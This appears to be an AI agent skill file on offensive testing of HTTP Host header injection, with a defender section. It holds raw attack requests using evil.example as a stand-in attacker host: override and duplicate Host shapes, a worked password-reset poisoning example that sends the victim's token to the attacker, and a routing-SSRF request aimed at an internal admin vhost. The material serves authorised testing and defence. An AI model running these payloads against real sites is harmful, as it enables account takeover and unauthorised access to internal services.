---
name: offensive-host-header-injection
description: HTTP Host header attack testing — abusing the Host (and routing overrides like X-Forwarded-Host) when an app trusts it to build absolute URLs or route requests. Covers password-reset poisoning (attacker host in reset links), web-cache poisoning via unkeyed Host, routing-based SSRF and access bypass to internal vhosts, authentication/validation bypass via duplicate or override headers, and virtual-host confusion. Explains injection shapes (override headers, duplicate Host, absolute-URI request line, port/line-wrap tricks). Use this when the app emits absolute links containing its own hostname, has password reset / email flows, sits behind a proxy or vhost router, or reflects the Host anywhere. Trigger terms: host header injection, host header attack, password reset poisoning, X-Forwarded-Host, routing SSRF, vhost confusion.
---

# Offensive Host Header Injection

Many apps trust the `Host` header (or proxy overrides like `X-Forwarded-Host`) as if it were safe, then use it to build absolute URLs, route requests, or make security decisions. If you control that value, you can make the app generate links to **your** host (poisoning password-reset emails and cached pages), reach internal virtual hosts the front door shouldn't expose (routing SSRF / access bypass), or confuse which site is being served. The header is attacker-controlled on every request, so the question is always "what does the app *do* with Host?"

## Quick Workflow

1. **Find Host sinks.** Absolute URLs in responses/emails containing the site's own hostname, redirects, password-reset/verification flows, and proxy-fronted routing.
2. **Test whether Host is trusted:** change `Host` (and `X-Forwarded-Host`) to an attacker value and see if it is reflected or used.
3. **Exploit the specific sink** — reset poisoning, cache poisoning, routing SSRF, or validation bypass.
4. **Try injection shapes** when a plain change is rejected (override headers, duplicate Host, absolute URI, port tricks).
5. **Confirm impact** (link points to you, internal vhost reached, cached for others).
6. **Record the exact header shape** that worked; strict Host allowlisting is the fix and the detection key.

## Injection Shapes

When the obvious `Host: evil.example` is validated, try the ways apps and proxies disagree:

```http
# 1. Override headers the app trusts over Host
X-Forwarded-Host: evil.example
X-Host: evil.example
X-Forwarded-Server: evil.example

# 2. Duplicate Host (front end reads the first, app the second — or vice versa)
Host: target.example
Host: evil.example

# 3. Absolute URI in the request line (RFC allows it; routing may ignore Host)
GET https://evil.example/reset HTTP/1.1
Host: target.example

# 4. Port / padding / line-wrap confusion
Host: target.example:evil.example
Host: target.example
 Host: evil.example
```

## Exploiting the Sinks

**Password-reset poisoning.** Trigger a reset for a victim with your Host injected; if the reset email's link is built from the Host, it points at `evil.example` with the victim's token. When the victim clicks, the token is sent to you → account takeover. Highest-value Host sink.

```http
POST /reset-password HTTP/1.1
Host: evil.example
...
email=victim@corp.example
```

**Web cache poisoning.** If the Host (or `X-Forwarded-Host`) is unkeyed and reflected into absolute resource URLs, a poisoned response is served to all visitors (see `offensive-cache-poisoning`).

**Routing-based SSRF / access bypass.** Behind a proxy that routes by Host, an internal vhost (`admin`, `localhost`, an internal app) may be reachable by setting `Host:` to its internal name while connecting to the public edge — reaching internal apps the front door was meant to hide.

```http
GET /  HTTP/1.1
Host: internal-admin
```

**Validation / auth bypass.** Apps that compare Host for "is this an internal request" or SSO callbacks can be tricked with override/duplicate headers.

## Framework-Specific Sinks

The sink is code that trusts the Host (or a proxy override) to build URLs or route:

- **Django:** `ALLOWED_HOSTS` misconfigured (`['*']`) plus `request.build_absolute_uri()` / `request.get_host()` in emails; the password-reset email is the classic sink.
- **Rails:** `request.host`/`request.base_url` and `default_url_options[:host]` set from the request; `*_url` helpers in mailers.
- **Flask / Werkzeug:** `request.host`, `url_for(..., _external=True)` without a configured `SERVER_NAME`.
- **PHP:** `$_SERVER['HTTP_HOST']` interpolated into links/reset emails (fully attacker-controlled).
- **Spring / Symfony:** absolute URL generation from the request when trusted-host/`trusted_hosts` validation is off.
- **Proxied stacks:** apps that trust `X-Forwarded-Host` from the client, or a front proxy and origin that disagree on which Host wins (duplicate-Host / absolute-URI confusion).

## Worked Example

Target: a Django app whose password-reset email builds the link with `request.get_host()`, `ALLOWED_HOSTS=['*']`.

Request a reset for the victim with an injected Host:

```http
POST /accounts/password/reset/ HTTP/1.1
Host: evil.example
Content-Type: application/x-www-form-urlencoded

email=victim@target.example
```
```http
HTTP/1.1 200 OK

Password reset sent.
```

The app accepted the request and generated the email using the attacker Host. The victim receives:

```
Subject: Reset your password
Click to reset: https://evil.example/accounts/reset/MQ/set-password/?token=abc123def...
```

When the victim clicks, their valid reset token is sent to `evil.example` — the attacker captures it and resets the account. If the plain `Host` is validated, try the override/duplicate shapes:

```http
POST /accounts/password/reset/ HTTP/1.1
Host: target.example
X-Forwarded-Host: evil.example
...
email=victim@target.example
```

Confirm by observing the link host in the delivered email (use your own account as the "victim" where possible). Record the injected header and the resulting attacker-hosted reset link.

## Detection / Defender View

Host attacks are visible as a mismatch between the connection target and the declared Host, plus reflected absolute URLs.

**Request-side markers (attack-payload signal):**
- `Host` not matching the requested site, or Host-override headers with off-site values: `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, `X-Original-Host`.
- Duplicate `Host` headers, absolute-URI request lines, or Host values containing a second hostname/port oddity.

**Response-side markers (review-tier, effects only):**
- An absolute URL, redirect `Location`, `<base href>`, or email link in the response that reflects the **attacker-supplied Host** — the reset/cache-poisoning signature.
- Internal-only content returned when Host is set to an internal vhost name (routing bypass).

**Defender fix:** validate `Host` against an allowlist of expected domains and reject mismatches, don't trust client `X-Forwarded-*` at the app, build absolute URLs from a configured canonical base (not the request Host), and ensure the front proxy and origin agree on a single Host.

## Engagement Cheatsheet

| Goal | Shape | Signal |
|---|---|---|
| Trust check | `Host: evil.example` | reflected / used |
| Override | `X-Forwarded-Host: evil` | link uses it |
| Duplicate | two `Host:` lines | FE/BE disagree |
| Absolute URI | `GET https://evil/..` | routing ignores Host |
| Reset poisoning | reset with injected Host | token link → attacker |
| Routing SSRF | `Host: internal-admin` | internal vhost served |

## Key References

- PortSwigger Web Security Academy — HTTP Host header attacks; James Kettle, "Practical HTTP Host header attacks."
- OWASP WSTG — Testing for Host Header Injection.
- RFC 7230 (Host header, absolute-URI request targets).
- CWE-644: Improper Neutralization of HTTP Headers for Scripting Syntax (and related input-trust weaknesses).

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
